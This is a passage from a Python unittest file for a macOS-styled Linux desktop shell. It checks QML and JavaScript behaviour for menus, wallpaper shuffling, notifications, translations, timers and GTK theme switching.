            + ";\nvar rightClick = path => { const entry = {path}; " + re.search(r"folder=(?:stackRoot=)?entry\.path;", source)[0] + " stackOpen = stackMenuOnly = true } }\nconst openStack = root.openStack;\n"
        self.assertEqual([run_qml(code, f"(() => {{ {step}; return log }})()") for step in steps], [["downloads"], ["/home/me/Work"], ["recent"], ["downloads"], ["/home/me/Work"]])


class SoundOfOnesOwn(unittest.TestCase):
    def test_a_file_that_was_never_chosen_is_asked_for(self):
        code = "const log = [], picker = {before: '', open: () => log.push('open')}, SettingsPreferences = {notifications: {sound: 'glass', soundFile: ''}}, root = {};\n" \
            + qml("settingsapp/SettingsContent.qml", "chooseSound", "soundNotChosen") + "const cancel = () => { root.soundNotChosen('sound', 'soundFile', picker); return n.sound };\n" \
            + "const n = SettingsPreferences.notifications, choose = s => { root.chooseSound('sound', s, 'soundFile', picker); return [n.sound, picker.before, log.length] };\n"
        self.assertEqual(run_qml(code, "[choose('ping'), choose('custom'), choose('custom'), (n.soundFile = 'file:///a.wav', n.sound = 'ping', choose('custom'))]"),
                         [["ping", "", 0], ["custom", "ping", 1], ["custom", "", 2], ["custom", "", 2]])
        # The last one: "Choose File…" and Cancel, long after, does not bring back a sound from before.
        self.assertEqual(run_qml(code, "[(choose('ping'), choose('custom'), cancel()), (choose('basso'), cancel()), (choose('custom'), n.soundFile = 'file:///a.wav', cancel())]"),
                         ["ping", "basso", "custom"])


class AiProvider(unittest.TestCase):
    def test_only_a_sign_in_chooses_chatgpt(self):
        source = (REPO / "overlay/services/IntelligenceState.qml").read_text(encoding="utf-8")
        body = re.search(r"if\(data\.status==='authenticated'\)\{(.*?root\.loginPending=false;)", source, re.S)[1]
        code = "const log = [], AiConfig = {set: (key, value) => log.push(value)}, answer = pending => { const root = {loginPending: pending}; log.length = 0;" \
            + body + " return [log.length, root.loginPending] };\n"
        self.assertEqual(run_qml(code, "[answer(false), answer(true)]"), [[0, False], [1, False]])


class MenuKeys(unittest.TestCase):
    def test_a_held_return_gives_the_command_once(self):
        code = "const Qt = {Key_Escape: 1, Key_Left: 2, Key_Down: 3, Key_Up: 4, Key_Return: 5, Key_Enter: 6, Key_Space: 7, Key_Right: 8}, log = [], subLoader = {};\n" \
            + "const root = {subIndex: -1, menuDepth: 0, opened: true, keyboardIndex: -1, pointerIndex: -1, items: [{label: 'Hide'}, {separator: true}, {label: 'Quit'}],\n" \
            + "  trigger(item) { log.push(item.label); if (this.closes) this.opened = false }, closeRequested() {}, stepRequested() {}};\n" + qml("ui/topbar/menubar/globalmenu/PopupMenu.qml", "nextEnabled", "keyPressed") \
            + "\nconst press = (key, isAutoRepeat = false) => { const event = {key, isAutoRepeat}; root.keyPressed(event); return event.accepted };\n"
        for key in (5, 6, 7):
            self.assertEqual(run_qml(code, f"[press(3), press(3), press({key}), press({key}, true), press({key}, true), log.join()]"), [True] * 5 + ["Quit"])
        self.assertEqual(run_qml(code, "[press(3), press(3, true), root.keyboardIndex]"), [True, True, 2])  # held arrows go on
        apple = "const Qt = {Key_Escape: 1, Key_Left: 2, Key_Down: 3, Key_Up: 4, Key_Return: 5, Key_Enter: 6, Key_Space: 7, Key_Right: 8}, log = [], recentRow = null, recentSub = {items: []};\n" \
            + "const root = {opened: true, recentIndex: -1, highlight() {}, stepRequested(by) { log.push(by) }}, rows = () => [], AppleMenuKeys = {press: key => ({row: -1, item: -1, action: key === 'right' ? 'next' : ''})};\n" \
            + qml("ui/topbar/menubar/applemenu/AppleMenu.qml", "keyPressed") + "\nconst press = key => { const event = {key}; root.keyPressed(event); return event.accepted };\n"
        self.assertEqual(run_qml(apple, "[press(8), root.opened = false, press(8), log.join()]"), [True, False, True, "1"])
        self.assertEqual(run_qml(code, "(root.closes = true, [press(3), press(5), press(5), log.join()])"), [True, True, True, "Hide"])  # closed is closed


class WallpaperShuffle(unittest.TestCase):
    def test_which_pictures_take_turns(self):
        item = lambda path, video=False: {"path": path, "video": video}
        mine, film, sand, sea = item("/me/a"), item("/me/f", True), item("/s/sand"), item("/s/sea")
        for personal, favorites, only, wanted in (([mine, film], [], False, [mine]), ([film], [], False, [sand, sea]), ([], [], False, [sand, sea]),
                                                  ([], ["/s/sea"], True, [sea]), ([mine, film], ["/s/sea", "/me/a", "/me/f", "#123456"], True, [mine, sea]), ([mine], [], True, [])):
            self.assertEqual(js("WallpaperShuffle.js", f"candidates({json.dumps(personal)}, {json.dumps([sand, sea])}, {json.dumps(favorites)}, {json.dumps(only)})"), wanted)

    def test_the_next_one_is_another(self):
        three = json.dumps([{"path": p} for p in "abc"])
        self.assertEqual(js("WallpaperShuffle.js", f"['a','c','x'].map(p => pick({three}, p, -1, (a, b) => a === b).path)"), ["b", "a", "a"])
        self.assertEqual(js("WallpaperShuffle.js", f"[0, .49, .5, .999].map(n => pick({three}, 'b', n, (a, b) => a === b).path)"), ["a", "a", "c", "c"])
        self.assertEqual(js("WallpaperShuffle.js", "(same => [pick([], 'a', 0, same), pick([{path: 'a'}], 'a', 0, same), pick([{path: 'a'}], 'b', -1, same).path])((a, b) => a === b)"), [None, None, "a"])

    def test_a_day_goes_on_while_the_computer_is_off(self):
        code = "const log = [], root = {}, FocusState = {}, WallpaperLibrary = {loaded: true, personal: [{path: 'a'}, {path: 'b'}], shipped: []}, favorites = [], apply = (n, t, i) => { options.path = i.path; log.push(i.path) };\n" \
            + "const Shuffle = (() => {" + (SERVICES / "WallpaperShuffle.js").read_text(encoding="utf-8").replace(".pragma library", "") + "\nreturn {candidates, pick, due}})();\n" \
            + "const previewPath = () => options.path, sameWallpaper = (a, b) => a === b;\n" \
            + "let now = 1e12; Date.now = () => now; const options = {path: 'a', shuffleSeconds: 86400, shuffleLast: 0}, hour = 36e5;\n" + qml("services/WallpaperSettings.qml", "next") \
            + "\nconst at = h => { now = 1e12 + h * hour; root.next(); return log.join('') };\n"
        self.assertEqual(run_qml(code, "[at(0), at(2), at(25), at(26), at(50), at(-5), at(18), at(19)]"), ["", "", "b", "b", "ba", "ba", "ba", "bab"])


    def test_the_copy_in_the_home_folder_is_the_same_picture(self):
        code = "const root = {}, Theme = {isDark: true}, options = {path: '/h/.local/share/quickintosh/wallpapers/a.jpg', pathDark: ''}, profile = () => options;\n" \
            + qml("services/WallpaperSettings.qml", "bundledName", "sameWallpaper", "previewPath") + "\nconst {bundledName, sameWallpaper, previewPath} = root;\n" \
            + (SERVICES / "WallpaperShuffle.js").read_text(encoding="utf-8").replace(".pragma library", "") \
            + "\nconst S = SHELL + '/assets/wallpapers/', list = ['a.jpg', 'b.jpg', 'c.jpg'].map(n => ({path: S + n}));" \
            + "\nconst next = random => pick(list, previewPath('', 'desktop'), random, sameWallpaper).path.slice(S.length);\n"
        installed = re.search(r'^OV="\$HOME(/.*)"$', (REPO / "tools/deploy.sh").read_text(encoding="utf-8"), re.M)[1]
        for shell in ("/h" + installed, "/nix/store/x-quickintosh-source-1"):
            here = f"const SHELL = '{shell}';\n" + code
            self.assertEqual(run_qml(here, "[next(-1), next(0), next(.99)]"), ["b.jpg", "b.jpg", "c.jpg"])
            self.assertEqual(run_qml(here, "(options.pathDark = S + 'b.jpg', [next(-1), next(0), next(.99)])"), ["c.jpg", "a.jpg", "c.jpg"])  # what is seen counts
            # One that was chosen from the package, before the shell was installed beside it.
            self.assertEqual(run_qml(here, "(options.path = '/nix/store/y-quickintosh-source-0/assets/wallpapers/a.jpg', next(-1))"), "b.jpg")
            self.assertEqual(run_qml(here, "(options.path = '/h/Pictures/a.jpg', next(-1))"), "a.jpg")  # only its name is the same


class ClassicIsland(unittest.TestCase):
    def test_what_rings_can_be_stopped(self):
        """ui/topbar/notch/NotchExpandedContent.qml shows the page of this kind."""
        kind = re.search(r"readonly property string primaryKind: (.*)", (SERVICES / "NotchState.qml").read_text(encoding="utf-8"))[1]
        for state, wanted in (({"alarmFiring": True}, "alarm"), ({"timerFiring": True}, "timer"), ({"alarmFiring": True, "topUrgent": {"kind": "bluetooth"}}, "alarm"),
                              ({"topUrgent": {"kind": "bluetooth"}}, "bluetooth"), ({}, "media")):
            root = {"ambientKind": "media", "alarmFiring": False, "timerFiring": False, "topUrgent": None, **state}
            self.assertEqual(run_qml(f"const root = {json.dumps(root)};", kind), wanted)


class IslandDashboardNotes(unittest.TestCase):
    def test_what_was_typed_is_kept(self):
        code = "const log = [], NotesState = {addNote: t => log.push('add ' + t), updateNote: (id, t) => log.push(id + ' ' + t)}, editor = {text: 'milk'};\n" \
            "const root = {edited: true, canValidate: true, composing: false, selectedId: 'a', current: {id: 'a'}};\n" + qml("ui/topbar/notch/dashboard/NotesModule.qml", "keep")
        for state, wanted in (({}, ["a milk"]), ({"composing": True}, ["add milk"]), ({"edited": False, "composing": True}, []), ({"canValidate": False}, []),
                              ({"current": {"id": "b"}}, ["add milk"]), ({"current": None}, ["add milk"])):  # it was deleted elsewhere meanwhile
            self.assertEqual(run_qml(code, f"(Object.assign(root, {json.dumps(state)}), root.keep(), log)"), wanted, state)
        source = (REPO / "overlay/ui/topbar/notch/dashboard/NotesModule.qml").read_text(encoding="utf-8")
        self.assertIn("Component.onDestruction: root.keep()", source)
        self.assertRegex(source, r"Binding \{\s+target: editor[^}]*restoreMode: Binding\.RestoreNone")  # the first key does not empty the note
        self.assertLess(source.index("root.edited = true"), source.index("root.selectedId = root.current.id"))  # nor get lost itself


class TakenPictures(unittest.TestCase):
    def test_the_shutter_is_for_a_picture_of_the_screen(self):
        code = "const log = [], options = {}, config = () => ({}), send = e => log.push(e.action), taken = () => log.push('taken'); let quietClipboardUntil, opened, busy, frame = {}; const root = {};\n" \
            + qml("services/CaptureState.qml", "announce", "finish", "finishRaw") + "\nconst announce = root.announce, box = {x: 0, y: 0, w: 1, h: 1};"
        for kind, wanted in (("copy", ["taken", "finishRaw"]), ("save", ["taken", "finishRaw"]), ("ocr", ["finishRaw"]), ("pin", ["finishRaw"])):
            self.assertEqual(run_qml(code, f"(root.finishRaw('{kind}', box), log)"), wanted)
        self.assertEqual(run_qml(code, "(root.finish('save', '/a', 1, 1), log)"), ["taken", "finish"])
        self.assertIn('if(copy){announce("copy");send({action:"scrollFinish"', (SERVICES / "CaptureState.qml").read_text(encoding="utf-8"))
        self.assertEqual(run_qml(code, "(frame = {editSelection: {}}, root.finish('save', '/a', 1, 1), log)"), ["finish"])  # Markup of a file

    def test_return_saves(self):
        source = (REPO / "overlay/capture/SaveDialog.qml").read_text(encoding="utf-8")
        self.assertRegex(source, r"TextField \{id:filename;.*onAccepted:if\(text\.trim\(\)\)root\.accept\(\)")

    def test_where_a_saved_picture_is_announced(self):
        source = (REPO / "overlay/capture/CaptureIntegration.qml").read_text(encoding="utf-8")
        self.assertIn("function onTaken(){root.playShutter()} function onCaptured(){root.captured()}", source)  # silent when it opens
        body = re.search(r"function onScreenshotSaved\(path\)\{(.*?)\n  \} function", source, re.S)[1]
        for state, wanted in (({}, ["island"]), ({"provider": "classic"}, ["notice"]), ({"visible": False}, ["notice"]), ({"on": False}, ["notice"]), ({"shot": False}, []),
                              ({"mode": "fullscreen"}, ["sound", "island"]), ({"mode": "fullscreen", "feedback": "flash"}, ["sound"]),
                              ({"mode": "fullscreen", "feedback": "off", "provider": "classic"}, ["sound"]), ({"feedback": "off"}, ["island"])):
            s = {"provider": "rosa", "visible": True, "on": True, "shot": True, "mode": "region", "feedback": "notification", **state}
            code = f"""const s = {json.dumps(s)}, log = [], path = '/a.png', I18n = {{tr: t => t}}, root = {{playShutter: () => log.push('sound')}}, Quickshell = {{execDetached: () => log.push('notice')}};
                const CaptureState = {{mode: s.mode, options: {{feedback: s.feedback}}}}, ShellConfig = {{options: {{topbar: {{islandProvider: s.provider, notchVisible: s.visible}}}}}};
                const Rosa = {{IslandConfig: {{s: () => s.on, on: () => s.shot}}, IslandBus: {{screenshotSaved: () => log.push('island')}}}};
                (() => {{{body}}})();"""
            self.assertEqual(run_qml(code, "log"), wanted, state)


class SpotlightNumbers(unittest.TestCase):
    def test_as_the_language_writes_them(self):
        folder = REPO / "overlay/ui/topbar/statusarea/spotlight"
        sums = {",": {"1.500+500": 2000, "10.000/2": 5000, "1,125*2": 2.25, "1.234,5": 1234.5, "1.5*2": 3, "0.125*8": 1, "1.000.000": 1000000, "max(1.5,2)": 2, "max(1.500, 2)": 1500, "3,14": 3.14},
                ".": {"1,500+500": 2000, "1.125*2": 2.25, "1,234.5": 1234.5, "1.500+500": 501.5, "3,14": 3.14, "max(1,500)": 500}}
        for mark, wanted in sums.items():
            self.assertEqual(js("SpotlightCalc.js", f"{json.dumps(list(wanted))}.map(t => evaluate(t, '{mark}').value)", folder=folder), list(wanted.values()))
        self.assertEqual(js("SpotlightUnits.js", "[convert('1125 m in km', t => ({ok: true, value: Number(t)}), n => '<' + n + '>').text, convert('2 km in m', t => ({ok: true, value: Number(t)})).value]", folder=folder), ["<1.125> km", "2000"])


class SpotlightTasks(unittest.TestCase):
    def test_a_double_click_does_not_delete(self):
        source = (REPO / "overlay/ui/topbar/statusarea/spotlight/SpotlightWindow.qml").read_text(encoding="utf-8")
        body = re.search(r"onTodoItemActivated: function\(id, done\) \{(.*?)\n {36}\}", source, re.S)[1]
        code = f"let now = 1000; Date.now = () => now; const log = [], win = {{markedTask: null, markedAt: 0}}, TasksState = {{removeTask: id => log.push('remove ' + id), toggleTask: id => log.push('mark ' + id)}}; const press = (id, done) => {{{body}}};"
        self.assertEqual(run_qml(code, "(press(1, false), now += 200, press(1, true), press(2, true), now += 400, press(1, true), log)"), ["mark 1", "remove 2", "remove 1"])

    def test_a_held_return_does_nothing_more(self):
        source = (REPO / "overlay/ui/topbar/statusarea/spotlight/SpotlightBrowser.qml").read_text(encoding="utf-8")
        self.assertRegex(source, r"event\.isAutoRepeat && \(k === Qt\.Key_Return \|\| k === Qt\.Key_Enter\)\) return true[^\n]*\n\s+if \(k === Qt\.Key_Escape\)")


class IslandNotifications(unittest.TestCase):
    def test_how_long_one_stays(self):
        source = (REPO / "overlay/rosa/overlays/Island.qml").read_text(encoding="utf-8")
        body = re.search(r"id: flashLife\n.*?onTriggered: \{(.*?)\n        \}\n    \}", source, re.S)[1]
        for state, wanted in (({"flashKind": "notif"}, ["", 0]), ({"flashKind": "notif", "notifHold": True}, ["notif", 1]), ({"flashKind": "osd", "notifHold": True}, ["notif", 1]),
                              ({"flashKind": "osd"}, ["notif", 1]), ({"flashKind": "osd", "stack": 0, "notifHold": True}, ["", 0]), ({"flashKind": "osd", "stack": 0, "hoverHold": True}, ["osd", 1]),
                              ({"flashKind": "osd", "off": True}, ["", 0])):  # its own switch in Settings > Dynamic Island
            s = {"stack": 1, "hoverHold": False, "notifHold": False, "off": False, **state}
            code = f"""const root = {json.dumps(s)}, notices = {{replyOn: '', notifSummary: 'x', notifStack: Array(root.stack).fill(0)}}, demos = {{showing: false}}, IslandConfig = {{on: kind => kind !== 'notif' || !root.off}}; let again = 0;
                const flashLife = {{restart: () => again++}}; (() => {{{body}}})();"""
            self.assertEqual(run_qml(code, "[root.flashKind, again]"), wanted, state)
        self.assertIn('onFlashKindChanged: if (root.flashKind === "" &&', source)


class MediaKeys(unittest.TestCase):
    def test_the_player_on_display(self):
        code = "const log = [], root = {activePlayer: {canTogglePlaying: true, canGoNext: false, canGoPrevious: true, togglePlaying: () => log.push('toggle'), previous: () => log.push('back')}};\n" \
            + qml("services/MprisState.qml", "key")
        self.assertEqual(run_qml(code, "['play-pause', 'next', 'previous', 'else'].map(root.key).concat(log)"), ["ok", "cannot", "ok", "cannot", "toggle", "back"])
        self.assertEqual(run_qml(code, "(root.activePlayer = null, root.key('next'))"), "no player")

    def test_times_of_an_hour_and_more(self):
        self.assertEqual(run_qml("const root = {};\n" + qml("services/MprisState.qml", "timeText"), "[0, 65.9, 3599, 3600, 4512, 36000, -3, undefined].map(root.timeText)"),
                         ["0:00", "1:05", "59:59", "1:00:00", "1:15:12", "10:00:00", "0:00", "0:00"])

    def test_a_live_stream_has_no_length(self):
        # What Firefox, Chromium (2^63 - 1 microseconds), a tape and a player that does not know say about it.
        players = "[null, {lengthSupported: false, length: 12.5}, {lengthSupported: true, length: 9223372036854.775}, {lengthSupported: true, length: 4512.3}, {lengthSupported: true, length: -1}]"
        self.assertEqual(run_qml("const root = {};\n" + qml("services/MprisState.qml", "lengthOf"), players + ".map(root.lengthOf)"), [0, 0, 0, 4512.3, 0])


class Translations(unittest.TestCase):
    def test_ours_win_and_a_broken_file_does_not_hurt(self):
        source = (SERVICES / "I18n.qml").read_text(encoding="utf-8")
        accept = re.search(r" function accept\(.*?\n \}", source, re.S)[0]
        run = lambda *texts: run_qml(f"let tables = {{en: {{a: 'x'}}}};\n{accept}", f"(accept('es', {json.dumps(texts)}), tables)")
        self.assertEqual(run('{"a": "1", "b": "2"}', '{"b": "3", "c": "4"}'), {"en": {"a": "x"}, "es": {"a": "1", "b": "3", "c": "4"}})
        self.assertEqual(run('{"a": "1"}', ""), {"en": {"a": "x"}, "es": {"a": "1"}})
        self.assertEqual(run('{"a": "1"}', "[]")["es"], {"a": "1"})

    def test_what_a_worker_says(self):
        code = "const root = {}, catalog = {'It is there': 'Ya existe', 'a: b': 'c'}, tr = text => catalog[text] || text;\n" + qml("services/I18n.qml", "problem")
        self.assertEqual(run_qml(code, "['It is there', 'It is there: Notes: old.txt', 'a: b', 'Something else: x', '', undefined].map(root.problem)"),
                         ["Ya existe", "Ya existe: Notes: old.txt", "c", "Something else: x", "", ""])

    def test_our_own_texts(self):
        check = load(REPO / "tools/check-translations.py", "check_translations")
        folder = REPO / "overlay/assets/i18n"
        english, more = json.loads((folder / "en.json").read_text(encoding="utf-8")), {c: json.loads((folder / f"{c}.more.json").read_text(encoding="utf-8")) for c in ("es", "pt_BR")}
        with tempfile.TemporaryDirectory() as tree:
            (Path(tree) / "assets/i18n").mkdir(parents=True)
            for code in more:  # as if Quickintosh had all but one of the others
                (Path(tree) / f"assets/i18n/{code}.json").write_text(json.dumps({k: k for k in english if k not in more[code] and k != "Wi-Fi"}))
            # And as if the texts that only Quickintosh translates were there.
            check.asked = lambda overlay: {"Wi-Fi": "a.qml", "No such text": "b.qml"}
            self.assertEqual(check.problems(tree), [f"{c}: no translation of {t}" for c in ("es", "pt_BR") for t in ("'Wi-Fi'", "'No such text' in b.qml")])

    def test_a_command_stays_the_same_command(self):
        folder = REPO / "overlay/assets/i18n"
        plain = lambda text: re.sub(r"-t '[^']*'", "-t", text)
        for code in ("es", "pt_BR"):
            commands = {k: v for k, v in json.loads((folder / f"{code}.more.json").read_text(encoding="utf-8")).items() if k.startswith("hyprshutdown")}
            self.assertEqual(len(commands), 3)
            for key, text in commands.items():
                self.assertEqual(plain(text), plain(key))

    def test_what_the_user_wrote_is_not_translated(self):
        theirs = re.search(r"readonly property bool theirs: (.*)", (REPO / "overlay/ui/topbar/statusarea/spotlight/SpotlightResults.qml").read_text(encoding="utf-8"))[1]
        for data, wanted in (({"isTodoItem": True}, True), ({"isShellCmd": True}, True), ({"group": "custom"}, True), ({"path": "/a"}, True), ({"group": "power"}, False), ({"isEmoji": True}, False)):
            self.assertEqual(run_qml(f"const row = {{isApp: false, modelData: {json.dumps(data)}}};", theirs), wanted, data)

    def test_texts_in_the_code(self):
        check = load(REPO / "tools/check-translations.py", "check_translations")
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "a.qml").write_text("""Text { text: I18n.tr("Say \\"hi\\"") + I18n.tr('It\\'s', 'x') + I18n.tr("a" + b) + I18n.tr(c) + I18n.tr("·") }""")
            self.assertEqual(check.asked(Path(folder)), {'Say "hi"': "a.qml", "It's": "a.qml"})

    def test_texts_of_the_rows_in_settings(self):
        check = load(REPO / "tools/check-translations.py", "check_translations")
        page = """function card(title, rows, footer) {} function row(label, kind, extra) {}
            // toggle('Not this one', true)
            card(page === 'vpn' ? 'A network' : other ? 'B' + x : 'Other', [info('Shown', 'a value'), toggle(item.name, item.on, 'act')], 'Some words.')
            choice('Pick One', ['First', I18n.tr('Clear', 'material'), '10 Mbps', 'VA-API', a ? 'Second' : name], 0, 'act', {key: 'none', description: 'A note, too'})
            button(data?.mode ?? x ? 'Go' : 'Don\\'t', busy ? 'Wait' : 'Start', 'reset'); this.row('no')"""
        self.assertEqual(sorted(check.rows(page)), sorted(["A network", "Other", "Some words.", "Shown", "Pick One", "First", "Second", "A note, too", "Go", "Don't", "Wait", "Start"]))
        self.assertEqual(check.rows("function toggle(name) {} toggle('inside')"), [], "another toggle()")

    def test_a_name_in_settings_is_not_translated(self):
        row = (REPO / "overlay/settingsapp/SettingsRow.qml").read_text(encoding="utf-8")
        self.assertEqual(row.count("I18n.tr(root.label)"), 0)
        shown = re.search(r"readonly property string shownLabel:(.*)", row)[1]
        self.assertEqual([run_qml(f"const label = 'Home', literal = {own}, I18n = {{tr: t => 'Inicio'}};", shown) for own in ("true", "false")], ["Home", "Inicio"])
        page = (REPO / "overlay/settingsapp/SettingsContent.qml").read_text(encoding="utf-8")
        for name in ("p.name", "user.fullName || user.name", "item.name", "server.name"):
            self.assertRegex(page, r"named\((?:toggle|row)\(" + re.escape(name) + ",")
        self.assertNotRegex(page, r"NixOS|this rice|another rice")

    def test_a_menu_is_as_wide_as_its_longest_option(self):
        code = "const root = {}, optionFont = {advanceWidth: t => t.length * 7}, I18n = {tr: t => t === 'Long' ? 'Predeterminado para la pantalla' : t}, control = {count: 2, textAt: i => ['Short', 'Long'][i], iconSources: [], width: 110, Window: {window: {width: 715}}};\n" \
            + qml("components/TahoeCombo.qml", "popupWidth")
        wide = len("Predeterminado para la pantalla") * 7 + 56
        self.assertEqual(run_qml(code, "[root.popupWidth(), (control.iconSources = ['', 'a.png'], root.popupWidth()), (control.Window.window.width = 240, root.popupWidth()), (control.literalChoices = true, root.popupWidth()), (control.width = 400, root.popupWidth())]"),
                         [wide, wide + 24, 224, 180, 400])


class Pomodoro(unittest.TestCase):
    CODE = """const root = {workMinutes: 25, breakMinutes: 5, longBreakMinutes: 15, phase: 'work', running: false, remainingAtPauseMs: 25 * 60000, _restored: false, _early: false, _save() { root.saved = true }};
const shown = () => [root.workMinutes, root.breakMinutes, root.remainingAtPauseMs / 60000];
"""

    def test_the_lengths_are_there_again(self):
        code = self.CODE + qml("services/PomodoroState.qml", "_phaseDurationMs", "_restore")
        for saved, wanted in (('{"work": 50, "rest": 10}', [50, 10, 50]), ("", [25, 5, 25]), ('{"work": 0, "rest": "9"}', [25, 5, 25]), ("null", [25, 5, 25]), ('{"work": 481, "rest": 480}', [25, 480, 25])):
            self.assertEqual(run_qml(code, f"(root._restore({json.dumps(saved)}), shown())"), wanted, saved)
        self.assertEqual(run_qml(code, """(root.remainingAtPauseMs = 60000, root._restore('{"work": 50, "rest": 10}'), shown())"""), [50, 10, 1])  # one that has begun goes on
        self.assertEqual(run_qml(code, """(root.workMinutes = 40, root._early = true, root._restore('{"work": 50, "rest": 10}'), [root.workMinutes, root.breakMinutes, root.saved])"""), [40, 10, True])

    def test_an_hour_and_more(self):
        for file, name in (("island-shelf/ShelfFocus.qml", "time"), ("ui/topbar/notch/dashboard/FocusModule.qml", "format")):
            code = "const root = {}, TimerState = root;\n" + qml("services/TimerState.qml", "formatRemaining") + "\n" + qml(file, name)
            self.assertEqual(run_qml(code, f"[0, 59000, 300000, 1500000, 3599001, 5400000, 28800000].map(root.{name})"), ["00:00", "00:59", "05:00", "25:00", "1:00:00", "1:30:00", "8:00:00"], file)


class CalculatorNumbers(unittest.TestCase):
    def test_as_the_language_writes_them(self):
        source = (REPO / "overlay/components/CalculatorApp.qml").read_text(encoding="utf-8")
        decimal = re.search(r"readonly property string decimal:(.*)", source)[1]
        for lang, wanted in (("en", ["1,234.5", "3.125", "-1,000"]), ("es", ["1.234,5", "3,125", "-1.000"]), ("pt_BR", ["1.234,5", "3,125", "-1.000"])):
            code = f"const root = {{}}, state = {{mode: 'basic'}}, I18n = {{lang: '{lang}'}}, decimal = {decimal};\n" + qml("components/CalculatorApp.qml", "formatted")
            self.assertEqual(run_qml(code, "['1234.5', '3.125', '-1000'].map(root.formatted)"), wanted)


class TrackpadSettings(unittest.TestCase):
    def test_the_trackpad_has_nothing_of_its_own_that_settings_changes(self):
        """What hl.device sets wins over the global option that Settings writes."""
        page = (REPO / "overlay/settingsapp/SettingsContent.qml").read_text(encoding="utf-8")
        offered = {name.replace("-", "_") for name in re.findall(r"'input:touchpad:([\w-]+)'", page)}
        self.assertGreaterEqual(len(offered), 5)
        shared = (REPO / "hypr/hyprland.lua").read_text(encoding="utf-8")
        for path in (REPO / "hypr").glob("*.lua"):
            for device in re.findall(r"hl\.device\(\{(.*?)\n\}\)", path.read_text(encoding="utf-8"), re.S):
                self.assertEqual({line.split("=")[0].strip() for line in device.splitlines() if "=" in line and "--" not in line} & offered, set(), path.name)
        for name in offered:
            self.assertRegex(shared, rf"\n            {name} = ", "the default")


class SoundOutputs(unittest.TestCase):
    def test_settings_offers_what_can_be_heard_and_what_is_in_use(self):
        code = "const node = (id, name, more) => Object.assign({id, name, audio: {}, isSink: true}, more), sink = node(3, 'echo_cancel_sink');\n" \
            + "const nodes = [node(1, 'alsa_output.speaker'), node(2, 'alsa_output.hdmi'), sink, node(4, 'mic', {isSink: false}), node(5, 'app', {isStream: true})], root = {}; let audible = null;\n" \
            + qml("settingsapp/LiveSettingsAudio.qml", "devices")
        self.assertEqual(run_qml(code, "[root.devices(true), (audible = ['alsa_output.speaker'], root.devices(true)), root.devices(false)].map(l => l.map(d => d.id))"),
                         [[1, 2, 3], [1, 3], [4]])


class Stopwatch(unittest.TestCase):
    def test_whole_seconds_where_nobody_counts_hundredths(self):
        code = "const root = {};\n" + qml("services/StopwatchState.qml", "formatSeconds")
        self.assertEqual(run_qml(code, "[0, 999, 61000, 3599999, 3600000, 36061000].map(root.formatSeconds)"), ["00:00", "00:00", "01:01", "59:59", "01:00:00", "10:01:01"])
        for path in (REPO / "overlay").rglob("*.qml"):
            source = path.read_text(encoding="utf-8")
            if "StopwatchState.formatElapsed(" in source:
                self.assertIn("StopwatchState.watchers += watched ? 1 : -1", source, f"{path} shows hundredths that stand still")


class StopwatchAfterARestart(unittest.TestCase):
    CODE = "let saved = null; const _file = {setText: t => { saved = JSON.parse(t) }}, root = {running: false, startedAtMs: 0, accumulatedMs: 0, _restored: false}; Date.now = () => 90000;\n" \
        + qml("services/StopwatchState.qml", "_save", "_restore", "start", "stop", "reset")

    def test_it_goes_on(self):
        for was, wanted in (('{"running":true,"started":50000,"elapsed":1000}', [True, 50000, 1000]), ('{"running":false,"started":5,"elapsed":7}', [False, 5, 7]),
                            ("", [False, 0, 0]), ("null", [False, 0, 0]), ('{"running":true,"started":"5","elapsed":"7"}', [False, 0, 0]), ('{"running":true,"started":90001,"elapsed":0}', [False, 0, 0]), ('{"running":true,"elapsed":1}', [False, 0, 0])):
            self.assertEqual(run_qml(self.CODE, f"(root._restore({json.dumps(was)}), [root.running, root.startedAtMs, root.accumulatedMs])"), wanted, was)

    def test_each_press_is_written(self):
        self.assertEqual(run_qml(self.CODE, "(root.start(), saved)"), {"running": True, "started": 90000, "elapsed": 0})
        self.assertEqual(run_qml(self.CODE, "(root.start(), root.startedAtMs = 80000, root.stop(), saved)"), {"running": False, "started": 80000, "elapsed": 10000})
        self.assertEqual(run_qml(self.CODE, "(root._restore('{\"running\":true,\"started\":5,\"elapsed\":7}'), root.reset(), saved)"), {"running": False, "started": 0, "elapsed": 0})
        self.assertEqual(run_qml(self.CODE, "(root.start(), root._restore('{\"running\":false,\"started\":5,\"elapsed\":7}'), root.startedAtMs)"), 90000)  # pressed before the file was read


class LookOfOtherApps(unittest.TestCase):
    """What services/Theme.qml runs when the look changes, on the files of a home folder."""
    def test_light_and_dark_reach_the_files_of_gtk(self):
        source = (REPO / "overlay/services/Theme.qml").read_text(encoding="utf-8")
        body = re.search(r"var script = (.*?)\n        systemProc\.running", source, re.S)[1]
        script = js("x.js", body, folder=self.folder({"x.js": ""}))
        home = self.folder({f".config/{name}": (REPO / "config" / name).read_text() for name in ("gtk-3.0/settings.ini", "gtk-4.0/settings.ini")})
        for look in ("Dark", "Light"):
            css = home / f"theme/MacTahoe-{look}/gtk-3.0/gtk.css"
            css.parent.mkdir(parents=True)
            css.write_text("")
        ours = home / ".config/gtk-3.0/gtk.css"
        ours.write_text(f'@import url("{home}/theme/MacTahoe-Dark/gtk-3.0/gtk.css");\n/* mine */\n')
        stubs = self.folder({"dconf": f'#!/bin/sh\necho "$2 $3" >> {home}/told\n',
                             # BSD sed (macOS) takes the word after -i for a suffix.
                             "sed": '#!/bin/sh\nif [ "$1" = -i ]; then /usr/bin/sed "$2" "$3" > "$3.new" && mv "$3.new" "$3"; else exec /usr/bin/sed "$@"; fi\n'})
        for stub in stubs.iterdir():
            stub.chmod(0o755)
        def switch(light):
            done = subprocess.run(["sh", "-c", script, "sh", *(("prefer-light", "MacTahoe-light", "/none", "light", "MacTahoe-Light", "false") if light else
                                                              ("prefer-dark", "MacTahoe-dark", "/none", "dark", "MacTahoe-Dark", "true"))],
                                  env=dict(os.environ, HOME=str(home), PATH=f"{stubs}:{os.environ['PATH']}"), capture_output=True, text=True, timeout=30)
            self.assertEqual(done.stderr, "")
            return ours.read_text(), (home / ".config/gtk-3.0/settings.ini").read_text()
        dark = switch(False)
        css, ini = switch(True)
        self.assertEqual(css, f'@import url("{home}/theme/MacTahoe-Light/gtk-3.0/gtk.css");\n/* mine */\n')
        self.assertIn("gtk-theme-name=MacTahoe-Light\n", ini)
        self.assertIn("gtk-application-prefer-dark-theme=false\n", ini)
        self.assertIn("/org/gnome/desktop/interface/color-scheme 'prefer-light'\n", (home / "told").read_text())
        self.assertEqual(switch(False), dark)
        kept = home / "dotfiles.css"
